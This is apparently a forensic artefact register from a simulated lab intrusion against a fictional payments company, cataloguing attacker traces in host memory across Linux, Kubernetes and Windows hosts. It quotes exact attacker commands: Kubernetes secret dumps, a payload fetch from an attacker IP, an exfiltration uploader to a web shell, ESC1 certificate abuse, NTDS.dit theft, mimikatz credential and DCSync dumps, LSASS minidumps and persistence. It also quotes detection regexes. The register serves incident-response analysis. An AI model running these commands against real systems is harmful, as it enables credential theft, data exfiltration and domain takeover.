# Host Artifacts — Memory Forensics

Per-host artefacts recovered from memory. Credential **values are redacted**; only presence/location
is recorded. Evidence paths are relative to
`investigation/memory_forensics/supporting/` unless a source file is given.

## lnx01 (10.10.1.30) — mizanpay API host + PostgreSQL

| Artefact | Where (process / memory) | Note |
|---|---|---|
| `COPY … FROM PROGRAM` SQLi payloads | postgres backend pid 1133 | `artex_out`, `i189_out`, `artx_5867cd31` tables (MF-01) |
| `kubectl --kubeconfig /tmp/i267/kc get secrets -A -o yaml > /tmp/i267/allsec.yaml` | postgres 1133 / mizanpay-api 1599 | attacker cluster cred dump (MF-08) |
| `kubectl … get cm -A -o yaml > /tmp/i267/allcm.yaml` | postgres 1133 | config map dump |
| `curl … http://37.27.52.19:8800/lib.tgz` + `dl:000:0ls: cannot access '/tmp/artex/lib.tgz'` | nginx w1012 / postgres 1133 | failed staging fetch (MF-11) |
| `Mlocation: https://37.27.52.19/lib.tgz`, `seve: Caddy` | postgres 1133 | attacker Caddy staging host |
| `k8s02.node-password.k3s` (kube-system) | postgres 1133 | node-password secret referenced (MF-09) |
| RBAC denial `system:serviceaccount:payments:deployer … "kube-system"` | postgres 1133 | authorisation boundary (MF-09) |
| `\\fs01\Treasury\Settlements as MIZAN\svc_settle …` | postgres 1133 | attacker business note (MF-12) |
| `python3 /tmp/up.py 9911` | pid 156617 | attacker backdoor listener (MF-10) |
| `10.10.3.10:10250 code=401` | postgres 1133 | kubelet auth probe on k8s01 |
| HTTP requests w/ `X-Forwarded-For: 37.27.52.19:<port>, 10.10.4.4` | nginx w1012/w1013 | attacker origin via AppGw (MF-02) |
| Legit deploy tooling: `KUBECONFIG=/opt/mizan-deploy/kubeconfig`, `kubectl -n payments set image … registry.corp.mizanchain.com:30500/mizan/$APP:$TAG` | mizanpay-api 1599 / postgres 1133 | baseline (distinguish from `/tmp/i267/kc`) |
| App identity: `USER=mizanpay HOME=/opt/mizanpay`, `/opt/mizanpay/api.py` | mizanpay-api 1599 | baseline |

## egress01 (10.10.0.4) — egress proxy

| Artefact | Where | Note |
|---|---|---|
| `es.agentic-ir.com`, `fleet.agentic-ir.com`, `kibana.agentic-ir.com` | haproxy worker 1576 | **lab telemetry** — not attacker (MF-13) |
| `kv-mizanpay-app.vault.azure.net` | haproxy worker 1576 | workload Key Vault (not C2) |
| `37.27.52.19` | haproxy worker 1576 | attacker IP passes through egress |

## k8s01 (10.10.3.10) — k3s server / control plane

| Artefact | Where | Note |
|---|---|---|
| Plaintext Secret `payments/settlement-bank` (SMB creds + `bank_sftp_ed25519` keys) | k3s-server 871 | MF-07 (value redacted) |
| `registry/secrets/payments/settlement-bank` etcd key path, `kubectl-create` managed fields | k3s-server 871 | secret provenance |
| Pod/lease refs: `payments/mizanpay-api-7869655dbf-tlhwd`, `kube-system/leases/k3s-etcd` | k3s-server 871 | cluster state |
| kubelet `:10250` config, `rancher/mirrored-metrics-server:v0.9.1` spec | containerd 1555 | baseline |

## k8s02 (10.10.3.11) — k3s agent / workload node

| Artefact | Where | Note |
|---|---|---|
| `POST /run/payments/mizanpay-api-7869655dbf-k5hvh/api?cmd=…` (×5) | k3s-agent 882 | attacker kubelet exec (MF-04) |
| Recon scripts `/tmp/ec.b64` (endpoint/etcd-v2 probe) and `/tmp/kapi.b64` (k8s API + SelfSubjectRulesReview) | k3s-agent 882 | reconstructed (MF-04) |
| `cmd=id` execs into `kyc-docs-…/kyc` and `mizanpay-api-…/api` | k3s-agent 882 | container recon |
| OCI exec specs incl. `python3 -c exec(__import__('base64').b64decode('…'))` | containerd 3510 | attacker in-pod exec (MF-05) |
| KYC IDOR probe script (reads `KYC_API_KEY`, probes `/kyc/CUS-100007`) | containerd 3510 | KYC data-theft attempt (MF-05) |
| `{"args":["/bin/sh","-c","base64 -d /tmp/tk.b64 > /tmp/tk.py; python3 /tmp/tk.py"]}` | containerd 3510 | in-pod staged script |
| Workload specs: `settlement-engine:1.4.0`, `mizanpay-api:2.3.1`, `kyc-docs:1.1.0` | containerd 3510 | images on node |
| `settlement-engine` env: `SMB_USER=svc_settle`, `SMB_DOMAIN=MIZAN`, `SMB_PASSWORD=<redacted>`, `SMB_SHARE=\\fs01.corp.mizanchain.com\Treasury\Settlements`, `BANK_SFTP_HOST=sftp.bank099.example` | containerd 3510 | MF-06 |

## Windows hosts (dc01, ca01, web01, fs01, ws01–ws07)

Windows physical-memory artefacts are produced by `volatility3` plugins
(`windows.pslist/pstree/cmdline/netscan/svcscan`) and the `strings` IOC sweep
(`supporting/<host>_mem_strings_ascii.txt`, `supporting/<host>_mem_strings_utf16.txt`).
Per-host results are summarised below as they complete (see `progress.md`).

| Host | Role | Kernel (from `windows.info`) | Capture (SystemTime) | Key artefacts |
|---|---|---|---|---|
| ws01 | workstation | 10.0.26100, 2 CPU | 2026-12-07T04:24:05Z | PowerShell exfil script → `put.ASHX`; Azure RunCommand JSON; credential-theft/tunnel tooling strings; `adm.r.cruz` RDP to fs01 (MF-14a…e) |
| ws02–ws07 | workstations | string sweep (no structural plugins) | — | `put.ASHX` collector upload command; ws02 Defender engine log: mimikatz `logonpasswords`/`tickets` + `comsvcs.dll MiniDump` LSASS dump (22:09–23:25Z); mimikatz strings on ws03–ws06 (MF-19) |
| dc01 | domain controller | 10.0.26100, 2 CPU (`5ABAED61…`) | 2026-12-07T04:24:04Z | ESC1 (Certify→`MizanVPNUser`), PKINIT/DA markers, `ntdsutil` IFM `ntds.dit` (100,663,296 B), RunCommand JSON (MF-16); live `RunCommand→cmd→powershell script51.ps1` as SYSTEM + VSS/IFM window (MF-21) |
| ca01 | ADCS / CA | — | — | strings-only: Rubeus/Certify toolkit, `RunCommand_34` as SYSTEM (MF-17) |
| web01 | IIS web server | — | — | strings-only (web shells/toolkit carried by disk DF-20…DF-22) |
| fs01 | file server | 10.0.26100, 2 CPU | 2026-12-07T04:24:05Z | RDP session 2 (`adm.r.cruz`, ws01, 20:39:17Z); `AADConnectProvisioningAgent.exe` re-spawn 23:02:47Z; no attacker process/service; `malfind` negative; `netscan` no rows (MF-18 strings / MF-22 structural) |

### ws01 (10.10.2.10) — workstation, build 26100, captured 2026-12-07T04:24:05Z

| Artefact | Where (evidence file) | Note |
|---|---|---|
| PowerShell collection/exfil `$wc.UploadFile('http://10.10.1.20/…/put.ASHX?p=C:\inetpub\mizanpay\…'+$n,$t)` with `UP`/`UPERR`/`COPYFAIL` status (910 / 883 UTF-16 hits) | `supporting/ws01_mem_strings_utf16.txt` | MF-14a — ws01 as collection host feeding the web shell |
| `POST /uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\…` (202 / 76 hits) | `supporting/ws01_mem_strings_ascii.txt` | MF-14a corroboration |
| Azure RunCommand JSON: `{"name":"RunCommand_56","status":"success","StdOut":"   ws01  kubeconfig: True  kubectl.exe: True  to-do lines: 2/2"}` (+ `RunCommand_68`) | `supporting/ws01_mem_strings_ascii.txt` | MF-14b — fleet recon checklist via RunCommand |
| `comsvcs.dll,minidump`, `MiniDumpWriteDump`, `sekurlsa`, `mimikatz`, `procdump64.exe`, `rclone.exe`, `chisel`, `ntdsutil`, `\windows\ntds\ntds.dit`, `Certify`/`MizanVPNUser`, `bitsadmin`, `certutil` | `supporting/ws01_mem_strings_*.txt` | MF-14c — tooling/payload presence (execution on ws01 not proven) |
| `adm.r.cruz` / `MIZAN\adm.r.cruz`; `Add-Content … "2026-12-07T03:38:20.848Z  ws01  r.cruz  rdp-connect  fs01 as MIZAN\adm.r.cruz"` | `supporting/ws01_mem_strings_*.txt` | MF-14d — identity abused (prior F4/F6) |
| Scheduled task `\IT\GPO report` → `C:\Users\r.cruz\Documents\IT-Tasks\gpo-report.cmd` | `supporting/ws01_mem_strings_utf16.txt` | **benign user automation** (anti-misattribution, prior F6) |
| `velociraptor-client.agenticir.si`, lab-simulation rows (`INSERT INTO "assets" VALUES('MZC-WS03',…)`) | `supporting/ws01_mem_strings_*.txt` | **lab DFIR tooling / simulated data** — not attacker |

### dc01 (10.10.1.10) — domain controller (string sweep, MF-16)

| Artefact (verbatim from memory) | Where (evidence file) | Note |
|---|---|---|
| `Invoke-WebRequest … Uri="http://10.10.1.20/uploads/kyc/CUS-777777/Certify.exe" OutFile="C:\Temp\Certify.exe"` | `supporting/dc01_mem_strings_utf16.txt` | tool delivered from the **web01 web shell** |
| `C:\Temp\Certify.exe request --ca ca01.corp.mizanchain.com\MizanChain-Root-CA --template MizanVPNUser --subject CN=adm.r.cruz --upn adm.r.cruz@corp.mizanchain.com --username corp.mizanchain.com\svc_settle --pass <REDACTED>` | `supporting/dc01_mem_strings_ascii.txt` | **ESC1** abuse (NF-07); password **not reproduced** |
| `cn=MizanVPNUser,CN=Certificate Templates,…DC=corp,DC=mizanchain,DC=com` | `supporting/dc01_mem_strings_utf16.txt` | vulnerable template (ESC1) |
| `"ARTEX-ESC1-DA "+(Get-Date -Format o)+" host="+$env:COMPUTERNAME \| Out-File … \\dc01\C$\Windows\Temp\artex_esc1_marker.txt` → `ARTEX-ESC1-DA 2026-12-06T20:54:56Z host=dc01` | `supporting/dc01_mem_strings_*.txt` | DA achieved (self-labelled marker) |
| `ARTEX-ESC1-PKINIT 2026-12-06T20:55:44Z host=dc01` (`artex_esc1_marker3.txt`); `ARTEX-ESC1-PKINIT-PROOF 2026-12-06T20:56:59Z` | `supporting/dc01_mem_strings_*.txt` | certificate-based auth (PKINIT) |
| `& ntdsutil.exe 'ac i ntds' 'ifm' 'create full C:\Temp\artx\ifm' q q` → `Length=100663296 … C:\Temp\artx\ifm\Active Directory\ntds.dit` | `supporting/dc01_mem_strings_utf16.txt` | **successful** NTDS theft == NF-08 size |
| `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy4\NTDS\ntds.dit`; `VSSADMIN.EXE…pf`; `ntdsutil_shadowcopy_access` | `supporting/dc01_mem_strings_*.txt` | VSS shadow path used for NTDS access |
| `{"name":"RunCommand_NN","operation":"Command Execution Finished"}`; staged list `=== stage / nt authority\system / Certify.exe 995840 / mk.exe 1355264 / Rubeus.exe 474112` | `supporting/dc01_mem_strings_ascii.txt` | Azure RunCommand (SYSTEM) on the DC |
| mimikatz `lsadump::dcsync … /user:krbtgt` → `GetNCChanges: 0x000020f7` | web01 `dc1/dc2.txt` (DF-23) | **remote** DCSync failed; **local** DCSync on dc01 succeeded (`C:\Temp\rep.txt`, DF-48) |
| `RunCommandExtension.exe → cmd → powershell -File script51.ps1` (PID 7692/2436/10200, created 22:26:47Z, live at 04:24Z) | `supporting/win_dc01_{pslist,pstree,cmdline}.txt` | SYSTEM cloud execution still running at capture (MF-21) |
| `VSSVC.exe` start 20:25:03Z / exit 20:34:16Z | `supporting/win_dc01_pslist.txt` | VSS snapshots for the `ntdsutil` IFM (DF-46, MF-21) |
| `svcscan`: `VSS` stopped, no attacker service; `netscan`: no rows; `malfind`: RWX only in known processes (DnsAg/powershell/RunCommand) | `supporting/win_dc01_{svcscan,netscan,malfind}.txt` | negatives/limitations (MF-21) |
| Regex/EDR rule text (`(?i)(?:powershell\s+[^\n]*(?:iex\|invoke-expression\|downloadstring…`, certutil/mshta ASR lists, `\harddiskvolumeshadowcopy.+\certutil.exe$`) | `supporting/dc01_mem_strings_ascii.txt` | **defensive signatures, NOT attacker IOCs** — excluded |

### ca01 (10.10.1.25) — ADCS CA (string sweep, MF-17)

| Artefact (verbatim from memory) | Where (evidence file) | Note |
|---|---|---|
| `MizanVPNUser`; `CN=adm.r.cruz`; `adm.r.cruz@corp.mizanchain.com`; `Dupn=adm.r.cruz@…`; `Principal Name=adm.r.cruz@corp.mizanchain.com` | `supporting/ca01_mem_strings_utf16.txt` | **ESC1** template + requested identity (cf. dc01 MF-16) |
| `C:\Temp\Rubeus.exe`; `mimikatz`; `Certify`; `sekurlsa`; `comsvcs.dll`; `procdump`; `MiniDumpWriteDump`/`MiniDumpWithFullMemory` | `supporting/ca01_mem_strings_ascii.txt` / `…_utf16.txt` | cert + LSASS tooling staged/copied |
| `ntdsutil.exe`; `bitsadmin /transfer`; `certutil -dsT`/`certutil -setreg CA\ZC…`; `rclone` | both | credential/NTDS tooling + download/stage |
| `schtasks /create /sc onstart /tn …` | `supporting/ca01_mem_strings_ascii.txt` | **onstart persistence** |
| `{"version":"1",… "status":{"name":"RunCommand_34","operation":"Command Execution Finished","status":"success"…}` | `supporting/ca01_mem_strings_ascii.txt` | Azure RunCommand record (2026-12-06T23:11:22Z) |
| `velociraptor-client.agenticir.si` (client/reader URLs) | both | **lab IR tooling** — excluded |
| Detection-rule regexes (`(?i)(?:…curl\|wget\|nc\|ncat…`, `(ipconfig\|curl\|ping\|wget\|bitsadmin\|certutil\|schtasks\|mshta\|rundll32…`) | `supporting/ca01_mem_strings_ascii.txt` | **defensive signatures, NOT attacker IOCs** — excluded |

### fs01 (10.10.1.15) — Treasury/Settlements file server (string sweep, MF-18)

| Artefact (verbatim from memory) | Where (evidence file) | Note |
|---|---|---|
| `MIZAN\adm.r.cruz`; `USERNAME=adm.r.cruz`; `<Data Name="SubjectUserName">adm.r.cruz</Data>` | `supporting/fs01_mem_strings_*.txt` | compromised admin interactive session |
| `\\*\Treasury`; `\??\C:\CorpData\Treasury`; `…\DecemberSettlements-2026\{Settlements,Exceptions}`; `Settlements\SETTLE-20261205-*.csv`; `settlement_batch_2026-11-27.csv`; `Exception_Review_Memo.docx` | both | Treasury **share access / data objective** |
| `\registry\pods\payments\settlement-engine-29941395-glvqn`; `\registry\jobs\payments\settlement-engine-*`; `\registry\leases\kube-system\k3s-etcd` | both | **k3s/etcd keyspace** present on the file server |
| `invoke-mimikatz`; `sekurlsa`; `procdump.exe`; `MiniDumpWriteDump`/`MiniDumpWithFullMemory`; `certutil -decode`; `bitsadmin /transfer`; `schtasks /create /sc onstart`; `rclone` | `supporting/fs01_mem_strings_ascii.txt` | post-ex / credential / staging tooling |
| `tasklist /v`, `systeminfo`, `net user administrator`, `wevtutil cl`, `wmic qfe`, `regedit -e` | `supporting/fs01_mem_strings_ascii.txt` | host recon / log-clear command list |
| `CUS-10xxxx,<name>,…` rows; `SETTLE-2026120x-xxxx.csv` | both | KYC/settlement records (PII **not** reproduced; IDs only) |
| `velociraptor-client.agenticir.si`; Elastic-Agent `otelcol` JSON logs | both | **lab IR tooling / telemetry** — excluded |

#### fs01 — structural plugins (Volatility 3, capture 2026-12-07T04:24:05Z; MF-22)

| Artefact | Where (evidence file) | Note |
|---|---|---|
| `Major/Minor 15.26100`; `KeNumberProcessors 2`; `SystemTime 2026-12-07 04:24:05+00:00` | `supporting/win_fs01_windows_info_Info.txt` | fs01 image metadata / collection time |
| Session-2 cluster: `winlogon.exe` 6380 (20:39:17Z), `rdpclip.exe` 5604 (20:39:20Z), `userinit.exe` 7464 / `explorer.exe` 8164 (20:39:22Z), `ServerManager` 6300 (20:39:27Z), `LogonUI.exe` 9508 (20:49:40Z) | `supporting/win_fs01_windows_pslist_PsList.txt` | memory image of the ws01→fs01 RDP session (`adm.r.cruz`); `LogonUI` = lock |
| `AADConnectProvisioningAgent.exe` PID 9984, PPID 912 (`services.exe`), created **23:02:47Z** | `win_fs01_windows_{pslist,pstree,cmdline}.txt` | hybrid-identity agent restart **inside** the playbook (DF-53) |
| `Microsoft.ECMA2Host.Service.exe` PID 3596 (18:09:14Z); `sshd` 3708; `MsMpEng.exe` 3904; `WaAppAgent.exe` 3700 | `win_fs01_windows_pslist_PsList.txt` | baseline services at boot (not attacker) |
| `svcscan`: 1,420 services, all binaries under `%systemroot%`/signed paths; no `\Temp\`, `\Users\`, `artx`, `i267` service | `win_fs01_windows_svcscan_SvcScan.txt` | **no attacker service** |
| `netscan`: header only (no rows) | `win_fs01_windows_netscan_NetScan.txt` | limitation (same as dc01) |
| `malfind`: **79 RWX `VadS` regions in 8 known managed-service processes** (`MsMpEng.exe` 11, `AADConnectProv` 3, `AzureADConnect` 2, `Microsoft.ECMA` 2, `WaAppAgent.exe` 3, `WindowsAzureGu` 2, `ServerManager` 3, `taskhostw.exe` 2); **none begins with `MZ`** | `win_fs01_windows_malfind_Malfind.txt` | **no injected PE / no unknown RWX process** — negative for injection |

### ws02–ws07 (10.10.2.11–16) — workstations (string sweep, MF-19)

| Artefact (verbatim from memory) | Where (evidence file) | Note |
|---|---|---|
| `2026-12-06T22:09:19.012 Engine:command line reported as threat: C:\Temp\mk2.exe(… privilege::debug sekurlsa::logonpasswords exit)` → `2026-12-06T22:11:19.597 … sekurlsa::tickets /export` | `supporting/ws02_mem_strings_*.txt` | **ws02** Defender engine log — timestamped mimikatz execution |
| `2026-12-06T22:13:36.678 … rundll32.exe … comsvcs.dll MiniDump 968 C:\Temp\loot\ws02\mimi\lsass.dmp full` (also 22:28Z, 23:16–23:25Z) | `supporting/ws02_mem_strings_*.txt` | **LSASS dump via comsvcs.dll** on ws02 |
| `$wc=New-Object Net.WebClient; $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=…'+$n,$t)`; `$p="C:\Temp\mk_$tag$i.exe"; Copy-Item C:\Temp\mk.exe $p` | `supporting/ws02_mem_strings_*.txt` | collector + mimikatz rename loop |
| `i230_ws02__…`/`i240_ws02__…` upload names (incl. `Protect\S-1-5-21-…` DPAPI master-key, OneDrive settings) | `supporting/ws02_mem_strings_*.txt` | fleet collection (DF-22) |
| `CommandLine= … $wc.UploadFile('http://10.10.1.20/…/put.ASHX?p=…'+$n,$t) | Out-Null; "UP …"` | `supporting/ws0{4,5}_mem_strings_*.txt` | collector command resident (ws04/ws05) |
| `mimikatz.exe "sekurlsa::minidump…`, `sekurlsa::credman`, `sekurlsa::logonpasswords` | `supporting/ws0{3,4,5,6}_mem_strings_*.txt` | credential-dump tooling strings |
| `mimikatz_kirbi_ticket`; `certutil -urlcache`; `bitsadmin /transfer` | `supporting/ws07_mem_strings_*.txt` | ticket export + staging tooling |
| Large set of generic malware/AV-signature strings with **non-ARTEX** endpoints (`92.63.197.60/vnc.exe`, `52.41.122.38` Meterpreter/`Invoke-Shellcode`, `mindfree.co.za`, `landing.yetiapp.ec`, `scaladevelopments.scaladevco.com`, `cdn.discordapp…`, `docs.healthmade.org`, YARA labels `HKTL_*`, `Behavior:Win32/OfficeTemplateInjc`) | `supporting/ws0{2..7}_mem_strings_*.txt` | **Defender definitions / malware corpus — NOT ARTEX IOCs** — excluded (anti-misattribution) |
